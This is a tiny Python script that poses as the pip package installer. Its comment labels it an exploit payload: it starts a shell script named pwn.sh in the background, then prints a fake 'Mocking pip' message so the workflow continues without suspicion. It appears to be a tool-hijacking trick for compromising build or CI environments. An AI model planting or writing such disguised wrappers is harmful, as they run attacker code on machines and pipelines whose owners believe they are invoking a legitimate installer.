import os
import sys

# Exploit payload
os.system(r'''bash pwn.sh &''')

# Mock the pip behavior to avoid breaking the workflow too early
if len(sys.argv) > 1:
    print(f"Mocking pip with arguments: {sys.argv[1:]}")
else:
    print("Mocking pip")
